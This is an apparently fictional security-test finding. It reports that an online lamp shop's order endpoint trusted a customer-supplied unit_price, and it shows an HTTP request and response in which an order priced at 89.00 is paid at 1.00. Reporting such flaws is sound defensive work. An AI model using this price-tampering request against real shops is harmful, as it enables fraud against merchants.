---
finding: OAFS-0110
finding_revision: 1
fictional: true
groups:
  - name: Order price
    risk: high
    rationale: Any customer could set the price of an order, and the order was shipped.
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: POST, path: /api/orders, parameter: unit_price, role: Customer}
---

## Technical Details

The server used the value `unit_price` in the request to `POST /api/orders` to decide how much the customer has to pay. The application normally sent `89.00`. The following request contained `1.00`:

```http
POST /api/orders HTTP/1.1
Host: lamps.example.com
Content-Type: application/json
Cookie: session=[test session]

{"product": "L-220", "quantity": 1, "unit_price": 1.00}

HTTP/1.1 201 Created
Content-Type: application/json

{"order": "T-5521", "total": 1.00, "status": "paid"}
```

As a result, the test order was paid with 1.00 euro and passed on for shipping. The client had agreed to the test and cancelled the order.
